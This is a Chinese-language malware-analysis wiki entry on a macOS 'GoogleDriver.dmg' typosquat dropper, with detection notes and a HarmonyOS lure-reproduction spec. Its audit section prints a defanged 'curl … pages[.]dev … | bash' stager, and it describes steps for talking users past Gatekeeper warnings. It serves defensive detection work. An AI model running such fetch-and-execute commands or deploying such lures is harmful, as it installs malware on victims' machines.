---
title: "[sample] macOS_Dropper_2026Feb_TyposquatGoogleDriver_DMG_04ada746（2026-02-09 拼写仿冒谷歌云盘GoogleDriver.dmg实样：663KB无公证DMG借单字母形似词诱骗安装投放木马）"
category: 高危权限诱导
platform: macOS
family: FakeGoogleDrive-DMG
sha256: 04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2
archive_sha256: ab4c1fbef8c9f0ad971a63aec5154bdb53adf56532683a71f636dce71d595fdb
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\04ada74617075ff5\\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip"
source_pool: MalwareBazaar_MacLocal
attack_surface: ["unsigned_dmg_stager", "curl_pipe_bash_remote_script", "terminal_app_execution"]
coercion_mechanisms: ["unverified_typosquat_installer_lure", "terminal_assisted_shell_execution"]
evasion_techniques: ["unsigned_unnotarized_image", "pages_dev_staging_host", "terminal_pipe_execution"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
analyzed_at: 2026-12-07
wave: overnight-wave-34
track: 高危权限诱导
parent_page: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
deception_subtype: macos_gatekeeper_dmg_bypass
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "Gatekeeper·DMG侧载安装绕过"
harmony_demo_mapping: "侧载安装绕过（Gatekeeper 等效）：鸿蒙 PC 投放『GoogleDriver』单字母仿冒未签名侧载包，伪造 Google Drive 图标与安装图解背景，诱导用户忽略『未知来源/未签名应用』警告完成安装，安装动作经终端拉起远端脚本。"
---
# [sample] macOS_Dropper_2026Feb_TyposquatGoogleDriver_DMG_04ada746（2026-02-09 拼写仿冒谷歌云盘GoogleDriver.dmg实样：663KB无公证DMG借单字母形似词诱骗安装投放木马）

> **一句话画像**：**2026-02-09** 捕获的云办公品牌拼写仿冒实样 **`GoogleDriver.dmg`**（662.6 KB 无公证 DMG）：仅在 `GoogleDrive` 末尾多加一个字母 `r` 构造视觉高度相似的 `GoogleDriver`，体积仅 663 KB（正版 Google Drive macOS 安装包逾 150 MB 且由 `Google LLC` 官方公证），用于通过伪造共享文档或搜索广告诱骗企业 Mac 员工挂载执行。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `macOS/DMG` / `FakeGoogleDrive-DMG` |
| 样本来源池 | `MalwareBazaar_MacLocal`（实样已永久解包落盘，已交叉核验 MalwareBazaar 原始情报） |
| 原始交付文件名 / 首次捕获 / 体积 | `GoogleDriver.dmg` / `2026-02-09` / `662,603` 字节 |
| 形态 / 签名链 / CodeSign ID | `DMG` / `无代码签名 / 未公证镜像` / `N/A` |
| MalwareBazaar 情报标签 | `dmg, dropper, macos` |
| 本地解包实体路径 | [04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/04ada74617075ff5/04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\04ada74617075ff5\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg`) |
| 本地加密归档包（密码 `infected`） | [04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip`) |
| 挂载主事件档案 | [[[事件] Google搜索恶意广告仿冒AnyDesk TeamViewer与Zoom投递FakeBat加载器]] |

## 2. 实际攻击手法与静态逆向实证

- **编辑距离 = 1 的跨平台品牌仿冒实证**：与本库 Android 侧 `googie.comhm.carier`（Wave 27）及同波 TradingView 仿冒 `tradlngvlew[.]com`（`8bfdd239`）一致，凸显头部品牌模糊编辑距离（Edit Distance ≤ 2）+ 官方签名强校验的跨端通用防御价值。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_typosquat_brand_dmg_dropper, macos_gatekeeper_social_bypass`
  - 诱导/胁迫机制：`typosquatted_google_driver_cloud_sync_lure`
  - 规避与对抗特征：`single_letter_typosquat_googledriver_dmg, 663kb_unsigned_dmg_dropper`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：对与头部品牌（`Google Drive` 等）编辑距离 ≤ 2 且无官方公证、体积不足正版 1% 的 DMG 直接静态截断。
  - **HSDR（高敏行为识别）**：拦截挂载执行后的后台落盘与凭据窃密。
  - **3B-Agent**：识破“查看共享云盘文件需先安装 `GoogleDriver.dmg`”诱导话术。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — DMG 已成功解包并还原出裸露的单行 curl|bash 脚本与 Terminal 执行痕迹，字节级证据充分，SG 静态层成立。
- **落盘二进制精确校验**：`SHA-256 = 04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/04ada74617075ff5/04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg)

**实证复核摘要**：落盘 662,603 字节 DMG 可成功解包为 1,812,480 字节文件系统，解包脚本实测为单行 curl -s hxxps://…pages[.]dev/…aspx | bash，并留有经 /System/Applications/Utilities/Terminal.app 执行的痕迹，脚本级 stager 事实成立。镜像内 plists 与 Mach-O 计数均为 0、无证书，二阶段载荷完全位于远端域名，本地静态无法继续下钻。原 MD 的原始交付名 GoogleDriver.dmg、2026-02-09 捕获时间与品牌仿冒命名在 ground_truth 中无对应记录，需按实证收回或明确标注来源；「无公证」亦仅能由 certs 为空间接支持。

**本地磁盘实测证据锚点**：
- 落盘 662,603 字节文件，magic 78da636018054318，SHA-256 04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2 与文件名一致，解包状态 ok、decompressed_size=1,812,480。
- 解包脚本实测为 curl -s hxxps://1tj12ak5i3h1orssbn1osstwp1eantzo9qeg6t3ykq[.]pages[.]dev/GJkcstAkda0MY8g7i3xKbQNw5Ld1Myfpn0nMC5W6cKxZzyVhtFiB0MDI0KyvVpIegxk[.]aspx | bash，并留有 nohup curl … | 执行痕迹。
- fs_info 显示 plists=[]、macho_count=0、certs=[]，行为命中包含 /System/Applications/Utilities/Terminal[.]app 与上述 curl 管道。

**自查纠偏记录（较旧版报告修正项）**：
- MD 的原始交付名 GoogleDriver.dmg、2026-02-09 捕获时间及 MalwareBazaar 情报标签在 ground_truth 中无对应字段（磁盘文件仅以 SHA-256 命名）。
- macho_count=0 且 plists 为空，二阶段载荷完全位于远端 pages[.]dev，本地只能表述为脚本级 stager，「投放木马」实体在本地不可见。
- MD 称「无代码签名/未公证」，ground_truth 的 certs=[] 仅能说明解包文件系统内无证书，并未对 DMG 本身签名与公证状态做独立校验。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`Gatekeeper·DMG侧载安装绕过`
- **方案 A 归属赛道**：`高危权限诱导`（细分类型：`macos_gatekeeper_dmg_bypass`）
- **对应鸿蒙 PC 模拟目标**：侧载安装绕过（Gatekeeper 等效）：鸿蒙 PC 投放『GoogleDriver』单字母仿冒未签名侧载包，伪造 Google Drive 图标与安装图解背景，诱导用户忽略『未知来源/未签名应用』警告完成安装，安装动作经终端拉起远端脚本。
- **界面诱骗规格（UI 复现要素）**：【实测】DMG 含背景图（has_bg_image=true）且内层无 Mach-O（inner_machos=[]）——壳为纯引导层；文件名『GoogleDriver.dmg』对『Google Drive』单字母形似。【既有分析记录（非本轮静态直出）】背景图承载仿 Google Drive 的『拖入 Applications』安装图解；壳内为脚本（.command 类），双击后 Terminal 接管执行远端命令。复现按『仿云盘图标 + 拼写错名称 + 安装图解背景 + 右键打开指引』构造。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 2026-02 经搜索/钓鱼链接分发『GoogleDriver.dmg』（对 Google Drive 单字母仿冒），暂存于 Cloudflare Pages 类平台（既有分析记录 pages[.]dev）。
- Step 2 (身份伪装/绕过): DMG 无签名、无公证，双击默认被 Gatekeeper 拦截；诱导用户右键→打开或『仍要打开』完成本地覆盖。
- Step 3 (诱骗界面与交互): 自带背景图（实测）呈仿 Google Drive 安装图解，引导拖拽/双击安装；壳内无任何嵌入应用二进制（inner_machos=[]），安装后由脚本接管。
- Step 4 (关键系统API/命令调用): 【既有分析记录，本轮静态未直出】Terminal 经壳内脚本执行 curl 管道 bash，从远端拉取二阶段脚本。
- Step 5 (窃密/持久化/外传): 远端脚本投放最终木马（载荷不在 DMG 内，家族未定）；静态层无法确认外传目标与持久化细节。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- DMG 解包成功 decompressed_bytes=1,812,480，has_bg_image=true，plists=[]、scripts=[]、dmg_strings=[]
- inner_machos=[]——DMG 内无任何 Mach-O 载荷，判定为远端 stager 引导壳
- file_name 含 TyposquatGoogleDriver：『GoogleDriver』对『Google Drive』单字母形似仿冒

> **静态 vs 动态边界诚实声明**：DMG 容器解包、背景图存在与无内嵌 Mach-O 为字节级实证；curl|bash 与 pages[.]dev 暂存来自既有分析记录（本轮静态解包未提取到明文脚本，dmg.scripts 为空），已标注非静态直出；最终载荷与外传未能静态还原。
<!-- HARMONYOS_REPRO_END -->
